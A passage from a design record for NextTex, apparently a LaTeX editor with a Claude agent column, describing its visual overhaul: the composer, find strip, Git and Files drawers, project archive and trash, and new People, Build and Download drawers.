counts in green and red at 11 px, and Show and Undo in the second ink,
keeping "Can't undo, you edited this" and the reverted line with its
ten-second Redo. The plan is rows with a 3 px rule each, green for what
is done and struck through, pen for the one in hand, the line colour
for what is to come, under "Plan" and its count. The permission card
keeps its shape from the overlays round: the first surface, the 3 px
warning rule, the headline, the command in a pre, the consequence and
the reason, and the answers with their keys. The plan is drawn where
the transcript puts it, which is before the agent's words rather than
after them as the page drew it, because the agent announces its plan
before it works; that is the transcript's order and is left so.

The header is one row: the agent's name; while a turn runs, the dot,
what it is doing and the elapsed time (a path shortened to the file's
name, since the transcript's row carries the whole path), and Stop;
"Auto" in the warning colour while the fence is lowered, one click
stepping it back; then Past conversations, What Claude reads and Fold
as icon buttons, the same buttons whatever the column's width (New
conversation was among them until the frame run moved it into the
composer's tools row, item 1.5 of section 57). The Usage button left the header: what a project has
cost is one sentence, and its place is the foot of the past
conversations, the sum over every one of them, "This project: $1.23
estimated, 14 turns, 2m 10s of model time, 120k tokens in (96k from
cache), 8.2k out", with the note about what the number is. Past
conversations and What Claude reads are views of the column rather than
panels beside it: each draws the same header with a back control in
front of its title, so the column is one place with one way back. A
past conversation is a row with its first question and when it was
filed, "Today, 14:20", "Yesterday, 17:48", "Tuesday 16 September", and
the date past the week; open, it is the record, with nothing on it that
could undo an edit or answer a card. What Claude reads is the memory
with Edit, the three uploadable kinds with Add and their files as 28 px
rows with Remove under the pointer, and the reusable prompts with "this
project's" or "Copy to project". It stood on the activity bar as a
ninth button from the bar's arrival until this, which the tracker
carried as a deviation from the page's eight; the welcome's actions
reach it through the column's handle, opening the column first when it
was folded or away.

The composer is one card on the first surface, 8 px round, with what
goes with the question as chips at its top (the selection, "Lines 43 to
45 of main.tex go with this", and any attached image with its
thumbnail and a remove), the box with no border of its own and the
placeholder "Ask Claude, or type / for a prompt" ("or answer above"
while a card waits), and one row of tools under it: Attach an image,
and one chip naming the model and what it asks about, "Sonnet 5, asks
first" or "Sonnet 5, without asking" in the warning colour, which opens
the one menu holding the model rows above a rule and the three
positions below it, the arrows walking both as one list; an agent that
never asks gets a chip with the model alone and a menu with one half.
Two controls where there were six icons and a Send button. The status
line sits between the chip and the send glyph and says something only
when there is something to say: "Waiting on your answer", "Claude is
working, yours will go next", "Enter to send" while a draft is typed.
The send glyph is the pen's, a 28 px round with the arrow, grey while
the draft is empty; Enter sends and Shift-Enter breaks a line. The
"Template and voice" button went with the row it sat in: its three
actions are the sections of What Claude reads. The new-conversation
question and the sentence that lowers the fence entirely open above the
card in the kit's confirmation block, the safe answer first and
focused. The welcome keeps its text and its three actions as cards on
the first surface, each naming what it adds and why; its second
paragraph still names the control under the box rather than promising
to ask, since the promise is true at one position and false at two.

## 51. The editor's own chrome: find and replace on the kit, the Vim bar

Item 2.10 of the overhaul. Most of what the page drew for the source
pane was already in place from earlier rounds: the gutter with its fold
chevron on the hovered and current line and its 3 px error and 2 px
warning bars, the active line wash, the fold pill, the dotted spelling
underline, the spelling menu and the selection bar on the kit's card in
the shell's palette, the viewing banner as a 32 px strip in the pen
wash, tooltips at the card's radius, and the diagnostics of §2.4. Two
things were not.

Find and replace was CodeMirror's own panel markup, restyled: two
labelled fields, three checkboxes with words beside them and four
buttons, on two lines, which is a form. The page draws one strip: a
field with the search icon, the query in the mono, and the three
toggles inside the field's right end as Aa, .* and ab, on the wash when
pressed; "2 of 12" beside it, saying which match the selection is on
and how many there are ("No matches" in the warning colour, "…" for the
first before any match is chosen, "10000+" past the cap); previous and
next as icon buttons; Replace, which adds a second field with Replace
and All; and the close. `frontend/src/panes/find-panel.ts` is that
strip, handed to `search({createPanel})`, in plain DOM because a
CodeMirror panel is a DOM node the editor mounts and a React root
inside the editor for four controls would be a second renderer for one
strip. The commands and the keys stay the library's: Enter is the next
match and Shift-Enter the previous, Enter in the replace field replaces
one, and Escape, Mod-f and F3 reach `searchKeymap` through the
`search-panel` scope. Two things the strip turned up. The section bar
that names the heading above the top of the pane sat at the pane's very
top and covered the find panel once the editor had scrolled past a
heading; it sits under the editor's top panels now, measured. And a row
that will not wrap has a min-content width the editor's column grew to,
forty pixels past its pane the first time the count read "No matches";
the panel contains its inline size.

The Vim status bar was the library's unstyled panel. It is a 24 px
strip on the second surface in the mono at 12 px, the mode in weight and
the command line at the right, and the mode is a word: the library
writes `--INSERT--`, the dashes being the emphasis a terminal needed,
and an observer on the bar takes them off each time the library rewrites
it. `writing.spec.ts` counts a query's matches, steps through them with
Enter and Previous, narrows them with Match case, opens the second field
with Replace and closes with Escape; `keymaps.spec.ts` reads NORMAL and
INSERT on the bar with no dashes; the fidelity harness renders
`find-vim`, the source pane with both, beside the page's dark strips
drawing.

**A table renders on hover, like a formula** (item 2.10a, raised by the
writer mid-run, "on the editor, can you preview tables on hover too?",
drawn on version 20 of the page and built on 20 September once they said
yes). Resting the pointer inside a `tabular`, `tabular*`, `tabularx` or
`longtable` opens the formula card with the table drawn as a table in the
card's body: the columns aligned as the spec says (`p`, `m`, `b` and `X`
read as left, `*{3}{c}` unrolled), the booktabs and `\hline` rules as
rules over the row that follows and under the last, a header row where a
rule follows the first row, a `\multicolumn` cell spanning its columns
with its own alignment, `\textbf` and `\emph` as weight and slant, and
maths in a cell, alone or beside text, set through KaTeX with the source
standing in until it loads; any other command reduces to its arguments'
text, a bare one to its name, so `\SI{2.7}{\electronvolt}` reads "2.7
electronvolt". The reader is fetched on the first table hovered, as the
thumbnail service is, so the entry chunk does not carry it; the first
version imported it statically and the bundle grew five kilobytes. Under the drawing sits the environment's opening line in
the mono and, when the body holds more than the thirty rows the card
draws, "and N more rows"; twelve columns is the other limit. The table is
set in the face KaTeX brings for the maths beside it, since the drawing
is of typeset output and no serif is loaded for the chrome. Maths inside a
cell still wins the hover: `mathAt` is asked first and `tableAt` only when
it says no, so a formula in a cell shows as a formula. `tableAt` scans the
hover's window rather than the paragraph, since a long table can hold a
blank line. `table-hover.test.ts` covers the parser (a booktabs table, a
`\multicolumn` header, an escaped `\&`, a `\\` inside braces, a cell
holding `$x^2$`, the three environments' specs, an optional space after
`\\`, and the row limit) and the finder; `table-hover.spec.ts` hovers a
cell of a typed table and finds the header, the counts, the alignment
classes, the rules, the KaTeX in the header and no source line (since
the frame run, section 57), hovers a formula inside a cell and finds
the maths, and reads "and 4 more rows" on a long one; the fidelity
harness renders `table-hover` beside the page's table card.

## 52. The preview's find, the prose blocks and the empty states on the kit

Item 2.11. The page field itself was already as the page draws it: the
page on paper white with the one hairline and the one shadow the
direction keeps, on the surround, with 16 px above and 24 px beside. The
preview's find bar was a 30 px strip of its own idiom, a bordered input
and three glyph buttons; it is the editor's find strip now, 40 px on the
second surface with the kit's field and the search icon, the count ("1
of 4", "Nothing found" in the warning colour), previous and next as icon
buttons and the close, so the two finds read as one feature, which the
page did not draw for the preview and which follows from drawing it for
the editor. The two empty states that offer a basic document use the
kit's ghost button. In Claude's prose and the Markdown pane a code
block and an inline code span take the control radius, a quote a 2 px
rule, and the copy control on a block is the kit's inline ghost button,
shown on hover where hover exists. Collaborators was already on the
kit's menu and rows. The fidelity harness renders `pdf-find`.

## 53. The Git drawer on the kit

The first half of item 2.12. Before a repository exists the drawer is
one sentence and two actions, as the page draws it: "Keep a record of
the project as a whole, beside the per-file history NextTex already
keeps. No account, no connection." with "Keep versions here" as the
ghost button and "Not now" beside it, and the note "Sending a copy to
GitHub is a separate step you can take later" under them, carrying the
way into the GitHub wizard; the card, its heading and its second
paragraph went. A repository with no remote gets the same shape with
its own sentence and "Back up to GitHub". With a repository the drawer
is the status row, a 7 px dot green when clean and amber with changes,
the branch in the mono, ahead and behind as arrows, and Pull or Back up
at the right; the group line "2 files changed", which also puts the
count in the drawer's heading; the files as 28 px rows with a chevron
that opens the patch under the row and the path that opens the file;
and at the foot the message field and "Commit and push". The list is
always open now; it used to fold behind its own count. The patch is
one block wherever a diff is drawn, the agent's chip, this drawer and
the history banner: the mono at 11.5 on 16, 4 px round on the second
surface, additions on the ok wash and removals on the error wash at 18
percent, context in the third ink. The wizard's fields and buttons are
the kit's. `git.spec.ts` reads the offer's sentence and its note; the
fidelity harness renders `drawer-git` and `drawer-git-offer`.

## 54. The Files drawer on the kit

The second half of item 2.12, and the last pane the overhaul rebuilt. The
drawer draws its own heading row now, as History does, because its four
buttons are the tree's own: "Files", the count of files, then New file,
New folder, Upload and Find a file as the kit's icon buttons, the last
marked when the field is open; the 26 px bar of three worded buttons and
a magnifier went. A drag over the heading still lands at the root. The
find field is the kit's, with the search icon and the count of matches
at its right end, "3 matches", where the count used to sit outside the
box. The rows are the kit's 30 px rows at 16 px a level: a folder
carries a chevron before its icon, the active file sits on the wash
rather than behind a pen stripe, the name in the ink and the extension
in the third ink, and the tail is the one cell the projects rows
introduced, the error count in the error colour at rest giving way to
the actions button under the pointer, always shown where nothing can
hover. A row something is dragged over takes the pen wash. The
file-row menu is the kit's, at 232 px with the items in their groups,
Rename carrying F2 and Move to trash carrying Del as hints, the trash
item in the error ink, and the question about deleting a file's history
inside the menu as the kit's confirmation block; its items are still
plain buttons a spec reaches by name, since the roving focus the role
promises is not there. The items array is the one `docs/design.md` is
checked against. Under the rows, at the drawer's foot, one line: "Drop
files here to add them to the project." The fidelity harness renders
`drawer-files` beside the page's Files drawer.

## 55. Projects can be archived or put in the trash, seen there, and restored

Raised by the writer mid-run on 20 September, during the visual overhaul
(item 3.1d): "fold in an archive and trash functions and a way to view and
restore archived and trashed projects into the projects screen." NextTex
registers projects rather than importing them, so until now the only way a
project left the list was "Remove from NextTex", which dropped the registry
entry and never touched the folder. That principle holds, and two
reversible states sit in front of it.

**The rule.** A registered project is `active`, `archived` or `trashed`.
Archived is out of the way and kept: a thesis that is submitted, an
application that is sent. Trashed is on the way out: it sits in the trash
until the writer deletes it for good or empties the trash, and "delete for
good" is what Remove was, the entry forgotten and the files left where they
are; NextTex still never deletes a folder. Opening a project makes it active
again, whichever state it was in, which is the one rule and the way back
for an archived project that turns out to be live.

**Server.** `RegistryEntry` in `nexttex/project.py` gained `state` and
`state_at`, so a registry written before this reads as all active;
`Registry.set_state(root, state)` writes them, `Registry.list()` carries
`state` and `stateAt`, and `relocate` keeps them, since the folder moved and
the project did not leave the archive. One new route, `POST
/api/projects/{project_id}/state` with `{"state": ...}`, answers 404 for an
unknown project and 400 for a state that is not one of the three; trashing
closes a live session the way `forget_project` does, because a window still
holding the project would go on listing it as open, and archiving does not,
because a window may still be holding it. The names avoid the three words
already taken: `trash` is a project's file trash, `archives` is the agent's
transcripts, `removed` is a collab share. `POST /api/projects/{id}/open`
sets the state active. "Empty the trash" is the client deleting each trashed
project with the existing `DELETE /api/projects/{id}`, so there is no second
route.

**Screen.** As drawn on version 19 of the direction page and agreed. A
row's actions are Open, Share, Zip, PDF, Archive and Trash; "Remove from
NextTex" with its confirm is gone, since both new states are reversible and
need none. Beside the heading two quiet links, Archived and Trash, open the
two views; until 4.7.0 the way in was a line under the list, "2 archived · 1
in the trash", shown only when there was something in it, which left an
install with nothing put away no way in at all (see the section on the way
to Archived and Trash below). The
Archived view has the heading "Archived" with "Back to projects" beside it
and rows offering Open, Restore and Trash; the Trash view has the heading
"Trash", rows offering Restore and Delete in the error colour, Delete
swapping the row's tail for "Delete from NextTex? The files stay where they
are." with Delete and Keep (the old confirm's words), and "Empty the trash"
under the rows with the same confirm for all of them. A trashed row is not
opened by a press on it: its way back is Restore. In both views the row's tail
at rest says the state and the day, "archived 3 September", "in the trash
since yesterday", where the projects' rows say when they were last opened,
and while the pointer takes the tail for the actions the stamp reappears
after the path, the swap the row already makes for the time, so it is
never lost. Neither view has New project or Other ways in; the find field and the sort
work in every view, and the count in the header line counts the view, "2
archived", "1 in the trash". A view with nothing in it says so in one
sentence with "Back to projects" under it. `visibleProjects` takes the
view, `viewCounts` counts them, `api.setProjectState` sets one, and
`ProjectSummary` carries `state` and `stateAt`. A project reopened by
`LAST_PROJECT` on reload opens whatever its state and becomes active by the
rule.

**Specs.** `projects-states.spec.ts`: Archive and Trash move a row to its
view and the quiet line counts, Restore brings it back, the views hide the
ways in and name their rows' actions, the find field works inside a view,
Delete asks first and forgets, Empty the trash asks once for all of them
and the files are still there, and opening an archived project lists it as
active afterwards. `projects-list.spec.ts` reads the six actions and
archives from the resting row; `moved-project.spec.ts` trashes and deletes a
row whose folder is gone. `tests/api/test_projects.py` covers the round
trip, the refusals, the old registry, opening, the closed session, delete
and relocation.

## 56. The visual overhaul, as a whole

The record of the run that gave the interface the look it has: 19 and 20
September 2026, two pushes, 3.0.0 for the workspace and 3.1.0 for the front
door. The sections above from §49 hold each surface; this one holds the
shape of the whole, so the reasons are in one place. The rules a later
change is held to are in `docs/style-guide.md`.

**What was asked.** The writer asked for a full visual overhaul and gave
three reasons: the interface looked generic, it was inconsistent from pane
to pane, and it felt dated or heavy. The inventory found three causes, not
one. Generic was the skeleton, a three-column IDE of accordions, tab strips
and a dense status strip, not the palette, which was well argued and was
not what anyone saw. Inconsistent was the absence of a kit: fifty-six
components hand-rolling their own buttons, rows, menus and sheets at five
literal heights and two radii. Heavy was the light theme's dark furniture,
a lit editor bracketed by two black columns that read as dark mode with a
hole cut in it, and the hairline border on every pane, row, chip and menu.

**The direction.** One sentence: the interface shows what the current act
needs and reveals the rest on intent. The writer made cognitive load a
standing principle at the start of the run, and that is where the
overhaul spent its boldness: actions under the pointer or on focus,
composer tools on focus, tool calls folded to one line, no badges or
counts or coloured dots, one accent with one meaning, menus short with
the destructive item last, settings grouped with the common ones first,
and every proposal saying what it removes beside what it adds. Around the
principle, discipline: planes not boxes (a border only where an edge is
information); the light theme lit throughout; the rail an activity bar
with one full-height drawer, at the writer's choice, because their
projects are either many short files or a couple of long ones with many
sections, so the tree or the outline stays open for long stretches and
neither may push the other out; one kit with one scale (radii 4, 8 and
12, heights 28 and 32, a 4 px grid); type roles one step up on one
family, Source Sans 3, with the serif I first proposed for headings
rejected as dated and removed from the interface entirely; motion that
answers the writer; the pen for the agent only; copy as part of the
design. Two grounds for the editor page in place of six, at the writer's
request, which is what earned the workspace push its x.

**How it was held to.** The direction was drawn before it was built: a
page of the two looks, then every drawer, the settings sheet, the
projects screen, the Claude column, the strips, and every menu and card,
revised over twenty-one versions in conversation until the writer said
"finalize", with the instruction that the implementation be as faithful
as possible to what they had been shown and checked against it at every
stage. So every item rendered its surface from the running app in both
themes, put the render beside the page's drawing, and fixed or reported
every difference before its commit; the tracker carried a state per
surface (matches, deviates, improves), and a functional improvement the
page had not drawn was recorded as one rather than hidden or held back,
by the writer's own rule. A surface the page never drew was drawn first
and waited for a yes. The order was built around what the code already
pinned: the furniture removal and the type change as the first two
commits of the workspace push so that clipping fallout had one cause, the
smallest strip first to prove the scale, the lazy panes in the middle,
the two contested files last, and every push preceded by a fidelity pass
over everything it touched.

**What it changed, in one list.** The tokens and the type roles (§2 and
§3 rewritten); the kit under `frontend/src/ui/` and every overlay on it
(`docs/architecture.md`'s kit section, and §8 for the deviations); the light theme lit throughout
(§1, §23); the activity bar and one drawer with the eight instruments
rebuilt, Papers made legible and the hover card for files the editor
cannot edit (§4); the strips and the tab strips (§5); the master-detail
settings sheet (§49); the Claude column with its views, its folded tool
calls and its two-control composer (§50); the editor's find strip and Vim
bar (§51); the preview's find and the prose blocks (§52); the Git and
Files drawers (§53, §54); the projects screen as a list under an app bar
with Share on a row, a job application among the presets, the agent
chosen in one sheet, and archive and trash with their views (§44, §55);
the figure hover as the tree's card; the README's screenshots; and this
guide's companion, `docs/style-guide.md`.

**What it left, and what settled it.** The table hover card (item 2.10a)
was drawn on the page and built once the writer said yes. The floating
pill, the frame's grey and the viewing banner's verb were shown side by
side on the page's "Deviations to settle" at the writer's request and
settled there: the redrawn pill with its shortcut in the tooltip, the built
grey, "Restore this". The seven surfaces the page had never drawn (the
lock's hover card, the join offer in its sheet, the update sheet, the
screen guide, the tutorial, the failure screen and the waiting screens)
were drawn on version 21, approved on 20 September with two conditions on
the tutorials, and built.

**The tutorials, up to date and on the kit (item 3.3).** The writer's
conditions on the approval were that the tutorials be up to date and
visually consistent, and close with Esc. The tutorial is the drawn panel:
on the second surface with the float shadow and no border, a header row
like the Claude column's with the close glyph, the contents as rows on the
wash under the pointer with the current one in ink weight (the pen bar
that marked it went, the pen being the agent's colour), and the prose at
the prose size. Its sentences were read against the app as built and the
false ones changed, the voice left alone: the bar and its drawer where it
said the file list and the left column's stack of panels, with the eight
buttons in their order and the second press that folds the drawer;
Settings under This project and While you write where it said the cog;
the composer's two controls and the send glyph where it said six buttons,
with the header's three; "What writes with you" and its three doors where
it said the Writing agent row; What the agent reads as a view of the
column; the Papers drawer's one field and its cards; Share on a row as
well as beside the name; the Deleted and Git drawers; History on the bar;
archive and trash from a project's row; and a sentence on what renders on
hover. The keyboard groups read "In the Files drawer" and "In the agent
column", and the group labels are sentence case rather than the tracked
capitals the style guide bans. The six figures were regenerated from the
overhauled app at 2x in both themes by `e2e/shots/tutorial.spec.ts`, whose
git figure now opens the Git drawer and is cut at the offer, and whose
composer figure is the composer card rather than a span from a header
button that moved; their sizes and captions follow. The screen guide is
the kit's card, "This screen", with a row per thing on the projects
screen as it is (a row, New project and the other ways in, find and sort,
the six actions and the two views, the bar, a missing folder), rows with
air between them and one rule over the foot note. Esc closes the tutorial
(except while the focus is in a text box, which stays), the contents list
alone when it is open (its Escape stops at the list), and never a sheet
open over the tutorial, whose Escape it is; the guide closes through
`useDismiss` and gives the focus back to the help button. The failure
screen's Reload is the kit's filled button; the waiting screens carry
`loading-screen` and `offline-screen`. `tutorial.spec.ts` under
`e2e/specs/` opens the tutorial from Settings, reads its heading and
eleven sections, finds none of the old interface's words and the new
one's present, reads the panel's look, and closes it with Esc, twice over
a sheet; and opens the guide from the projects screen and closes it with
Esc. The fidelity harness renders `tutorial`, `screen-guide`,
`update-sheet` (its reachable state on the harness's instance is "could
not reach the repository", not the waiting update the page draws) and
`offline`; the failure screen is not rendered, since it cannot be reached
honestly from a spec. With these, no file wears `.quiet`, `.ghost-button`
or `.pen-button`, and item 3.5 retires the three from the stylesheet.

## 57. The frame, three drawers, and a reference that shows what it points at

The run after the overhaul, planned on 20 and 21 September 2026 against
version 44 of the direction page and shipped as 3.2.0. The writer opened
3.1.0 on a real manuscript and said the top bar did not fit the rest of
the view: a 40 px strip on the drawer's own plane, the name at one end
and two buttons at the other, with every column starting again under it.
Three ways were drawn and the writer chose the one with no title bar,
then asked for the contrast the first drawing of the workspace had
suggested and the built one lacked, on the heads, on the bar and on the
feet.

**The frame (items 1.1 to 1.3).** There is no title bar. The project's
name and its switcher head the left column as a 36 px row over the
activity bar and the drawer, the mark centred on the bar's 44 px column
and the name starting on the drawer's 14 px gutter, so the row's two parts
sit over the two columns they head; when the drawer is folded or overlays
(below 1100 px) the row is the bar's width and holds the mark alone, the
name in its tooltip. The four first rows, that name row, the source tabs,
the preview tabs and the Claude header, are one band across the window on
`--surround`, the darkest plane, and so are the activity bar and the
28 px strips under the source and the preview, so the window reads as a
frame, a band across the top and a strip down the left, holding four
panes on their own planes. On the surround the inactive text is the
second ink and never the third, which measures 4.4:1 on the light
theme's frame; `contrast.test.ts` holds the band's components to it. The
fold button left the row, the bar's second press being the fold. And the
line between panes went: the writer found it unnecessary, and the page
had never drawn one. The divider keeps its hit zone and paints nothing at
rest, showing the hint colour while the pointer rests on it or drags it;
the overlay column and the overlay tutorial panel are lifted by the float
shadow rather than edged. Share and Download keep a place at the end of
the name row until the People and Download drawers take them.
`layout.spec.ts` reads the four heads as one 36 px line on the surround,
the feet and the bar on it, the mark on the bar's centre and the name on
the Files heading's left edge, the divider transparent then hinted, and
the drag still resizing; and, below 1100, the row at the bar's width with
the drawer overlaying under the band.

**The four feet (item 1.4).** The writer wanted the strips under the
source and the preview kept where they were, "segmented by pane", and
then, for the frame to close, "the bug icon and report bug as the footer
when a drawer is open" and "something useful as the footer for the
Claude panel too so it's symmetric". So every column ends in a 28 px
strip on the surround. The drawer's (`drawer-foot`, under whichever
drawer shows, gone when the drawer is folded) holds one quiet control,
the report glyph and "Report a problem" (`report-problem`), which opens
the report sheet; the report was a branch of the update footer and so
could only be reached from the projects screen, and it is its own
component now, `frontend/src/panes/ReportSheet.tsx`, mounted by that screen's app bar
and by this foot, since a problem is usually met with a document open.
The Claude column's (`agent-foot`, under the composer in the live view)
reads what the project's conversations have cost, "12 turns, $0.42",
from the same `usage` the column already refreshes at the end of each
turn, with "Usage" (`usage-open`) at its right opening the past
conversations, whose foot is the breakdown; the header carries no Usage
control, as before. Two decimals in the foot, since it is a glance, and
three in the breakdown. `feet.spec.ts` reads the four feet as one 28 px
line on the surround at 1680, each the width of its column; the tally
before and after a scripted turn and Usage landing on the breakdown; the
report sheet opening from the foot with the document still in place;
and the foot following the drawer from Sections to History and going
with the fold.

**New conversation in the composer (item 1.5).** "Put the new chat icon
to the left of the attach icon." The control that starts a conversation
afresh sat in the column's header with the archive and the reading list;
it is the composer's first tool now, left of Attach, the same icon button
with the same label, confirm and behaviour, since starting afresh belongs
where the writing happens and the header keeps what is about the record.
The confirm still opens above the composer and puts focus on Keep this
one. `agent.spec.ts` reads it left of Attach in the tools row.

**The open tab is the pane (item 1.6).** The overhaul's strip marked the
tab in front with a 2 px ink underline and drew nothing between the
others, and the writer, with a real manuscript's tabs in front of them,
said: "there is no separator between them. I don't like the little
underline thing." Four drawings later they chose the one where "an open
tab can match the edit background or the preview background so it
contrasts from the rest. It's the way Windows Terminal does it", with a
short divider parting the rest. So the tab in front is the pane's own
block: the pane's surface with the card radius on its top corners, the
first ink at medium weight, meeting the pane below with no rule, so the
open file reads as the top of the pane. The other tabs sit on the band in
the second ink, the extension one step quieter by weight rather than by
ink (the third does not clear the light frame), parted by a 16 px rule in
the line colour drawn as a `::before` on every tab but the first and
hidden on the open tab and on the tab after it, so no rule touches the
block; the hover wash stays on the band's tabs; the strip's left padding
went to 0 so the block meets the pane's edge. The pen underline for a
file Claude is editing this turn became a 2 px pen rule along the top of
the block, since the underline is gone, as the page's strip drawing has
it. The close control, the compiling
dot, the stale ring and the preview's + are as they were.
`tab-strips.spec.ts` reads the open tab's surface, radius and missing
underline, the rule between two tabs not in front and none beside the
one that is, and the first tab at the pane's edge, in both themes; the
fidelity harness's `strips` and `frame` surfaces sit beside the page's
two strips.

**People (item 2.1).** "Make the download button and share button a part
of the side launcher", and "for the share panel, make it the collaborator
management hub: a place where the user can see collaborators, invite new
ones, kick out existing ones." So the bar has a People button between Git
and Build (two heads, one stroke, from the page's own glyph set), and its
drawer is the share panel's body laid out for a drawer, as the page draws
it: the heading row "People" with a Make an invite icon button once the
project is shared; not shared, the two sentences over one filled "Share
this project" and a note that an invite is for one person and usable
once; shared, "In this project" over a row per member, "You" first in
the file you are in, each row with a presence dot in the collaborator's
colour, filled while they type and outlined while they are only present,
the name, and at the right the file they are in, or "connected" for an
install whose link is up with no cursor, or "not connected" with the dot
in the third ink, and Remove on the row's hover with the disconnect
confirm in place; the invite, once made, in a mono field with Copy under
"An invite for one person, usable once" and a note saying it expires in
a week (the page's note said a day; the server's `INVITE_TTL_SECONDS` is
seven, so the drawer says what is true); the foot "Stop sharing" in the
error ink at the left, with the leave confirm and its delete-my-copy box,
and "Make an invite" as the ghost button at the right. The two records a
row is made of do not know each other: the share's member list carries
peers and links, the live collaborators carry cursors and colours, and
the row joins them by name. The logic left `SharePanel.tsx` as
`useSharing`, with the words for the three rare states and the two
confirms as components, so the sheet the projects screen opens on a row
and the drawer are two layouts of one thing; sharing from the drawer
announces itself to the browser as a `collab_peers` event, so the
heading's plus appears the moment the project is shared. Inside a
project the Share button, the `sharing` state and the sheet mount went;
the faces at the end of the source tabs open the drawer, and the popover
they used to open went with it. `share-panel.spec.ts` opens the drawer
from the bar, shares from it, reads the invite and the member rows, and,
with a member written into the share's record and a second window
carrying their name, reads the file on their row and removes them;
`kit.spec.ts` reads the 28 px control on the drawer's heading;
`menus-contrast.spec.ts` sweeps the drawer where it swept the sheet; the
fidelity harness renders `drawer-people` and `drawer-people-empty` beside
the page's two drawings.

**Build (item 2.2).** "Make the compiler/warnings a drawer in the
launcher too. Put the compile/rebuild button in there too. As a
shortcut, double clicking the compiler drawer icon should rebuild", and
"obviously clicking on the warning or build error at the bottom of the
editor should now open the side drawer." The error list was a tray
under the source pane, opened from the strip's count, with a resize
handle and a header bar that closed it; it is the Build drawer on the
bar now, between People and Before you submit, its glyph the page's
hammer, and its body is `Diagnostics.tsx` laid out as the page draws
the drawer: the build's state on the first line as the strip words it
(the dot, "2 errors, 1 warning", the time), the document choice under
it when more than one is previewed, the shell-escape question and the
Start here card as they were, the rows on their grid with the severity
bar, the mono line number, the message, the file when it differs and
Fix and Copy on hover, the open row's explanation and What to do and
the install card, "Show the raw log" as one quiet line above the foot
rather than a button in every open row, and a foot with Rebuild as the
ghost button and Rebuild everything as the quiet one. A clean build
shows its result without repeating the controls or shortcuts. The
heading row carries a Rebuild icon button. The
tray gate went from `App.tsx` (its three heights, its state, the row
handle and the mount under the strip); the strip's state words show the
drawer in every state and never fold it, since the count is a way in
rather than a switch, and the strip's control is no longer disabled in
the states where the tray had nothing to open, because the drawer
always has the state and the way to build again; F8 and Shift-F8 show
the drawer on the way to a row as they opened the tray. The bar's Build
button toggles as every bar button does, ignores the second click of a
double-click (it would fold what the first showed), and on the
double-click shows the drawer and rebuilds, so the result lands in
view. `layout.spec.ts` opens the drawer from the strip, presses the
strip again and finds it still there, folds it from the bar,
double-clicks the bar and sees a build start, and reads a clean
project's sentence, its foot and its heading button; `bib-check.spec.ts`
still lands F8 on the row; `clipping.spec.ts` and the fidelity harness
close the drawer from the bar.

**Download (item 2.3).** "Make the download button ... a part of the side
launcher", and "have the download drawer auto populate with the docs as
they are created." The downloads were a menu under a button on the
title bar ("The download menu lists every document", above); they are the Download drawer on the bar now,
between Before you submit and Deleted, `DownloadPanel.tsx`, as the page
draws it: "Whole project" with its file count and size from the tree
and a `.zip` chip; "Documents"; one block per document from the store's
`previews` and `candidates`, which the tree's scan keeps current, so a
new `.tex` with a `\documentclass` appears as soon as it is saved, each
block with the stem, a line saying "12 pages, built 0.7 s" from the
build's own facts (the compile result carries `pages` now, from the
log's "Output written" line) or "not built yet", and a chip per format,
`.pdf` always and `.docx` `.html` `.md` when the machine has pandoc; a
document that has not been built has its chips waiting, outlined, since
the PDF does not exist and previewing it builds it; and a note at the
foot saying what counts as a document. The chips are the kit's new
`ChipButton`, a chip that is a button, taking the surface it sits on and
an outlined disabled form, added to the guide with the item. The menu,
its private chip and its `under()` placement went from `chrome.tsx`,
which keeps the fetch functions and `EXPORTS`; the name row is the mark
and the name alone now, the last of the title bar's controls gone; the
preview strip's Download (`save-pdf`) stays, since it is about the page
in front. `toolbar.spec.ts` opens the drawer from the bar, reads the
three blocks, the built document's live chips and the unbuilt one's
waiting ones, fetches a PDF by its path with the drawer staying put, and
saves a new document from outside the window to see its block appear
without a reload, its chips waking with its first build;
`export.spec.ts`, `download.spec.ts` and `a11y.spec.ts` reach the drawer
where they reached the menu; `kit.spec.ts` reads the kit's menu on the
source tab's; the fidelity harness renders `drawer-download` and
`drawer-download-empty` beside the page's two drawings.

**The formula and table cards show the thing only (item 3.1).** "For the
equation preview on hover, don't show the LaTeX for the equation. It's
already in the editor and is redundant. Same thing for the table
preview: just show the table and not the LaTeX code." So the formula
card is the rendered maths and nothing under it, and the table card is
the table, with "and 4 more rows" when there are; the source's first
line still stands in while KaTeX or the table reader loads, since it is
the right size and useful for a moment, and is replaced when they land.
`writing.spec.ts`'s formula case and `table-hover.spec.ts` read the card
without its source line; the fidelity harness's `math-hover` and
`table-hover` sit beside the page's cards.

**The scan notes the environment a label is in (item 3.2).** So the card
can draw the thing, each label the scan finds carries its innermost
figure, table or maths environment: `environment_index` in
`nexttex/symbols.py` walks a file's `\begin` and `\end` edges once with
a stack, dropping an `\end` with no `\begin` and a `\begin` never
closed so a draft indexes what it can, and `environment_facts` gives a
label `env`, a figure's first `\includegraphics` path as `graphic`, a
figure's or table's `\caption` group as `caption`, a table's inner
`tabular`, `tabular*`, `tabularx` or `longtable` (the environment
included) or a maths environment's inner text as `body`, cut at 4000
characters with `bodyCut`. A section label carries none of these; a
`subfigure` is the innermost; a label inside a `\caption{...}` is in
its figure. The labels are found by position now rather than by line,
the line counted on the way. `tests/test_symbols_environment.py` holds
the cases; `tests/api/test_symbols_numbers.py` reads a figure label's
`env` and `caption` beside its number after a build; the compile result
carries `pages` for the Download drawer's line from the same log.

**The reference card draws the thing (item 3.3).** "For the figure and
table references that appear in the text like `\ref{fig:uracil_pes}`,
could we have the preview show up on hover?" `refPreview` in
`latex-links.ts` chooses from the label's `env`: a figure whose graphic
`imageTarget` resolves draws the picture through the thumbnail service
in the `nx-thumb` box as the `\includegraphics` hover does; a table
with a body parses it with `parseTabular` and draws it with `drawTable`;
a maths environment with a body typesets it through KaTeX in display
mode, wrapped back in its environment where KaTeX knows it (`equation`,
`align`, `alignat`, `gather` and their starred forms) and in `aligned`
where it does not. The card's order is the page's: the line saying what
the reference says on top ("Figure 3, on page 7", or before a build the
kind from the environment, "Figure"), the picture, table or equation,
the caption in the second ink through `plainText`, then the place in
the mono (`main.tex:88`, as the page draws it, where the card said
"main.tex, line 88"), the Ctrl-click hint and the two verbs. A section
label, or a figure whose graphic the project does not hold, draws the
card as before. `latex-links.test.ts` covers the choice;
`latex-links.spec.ts` hovers a `\ref{fig:}` and finds the picture and
the caption, a `\ref{tab:}` and finds the table with a cell, an
`\eqref` and finds the KaTeX, and a `\cref` to a section drawing as
before; the fidelity harness renders `ref-figure`, `ref-table` and
`ref-equation` beside the page's three cards.

**The bar's eleven, remembered (item 2.4).** The drawer the bar
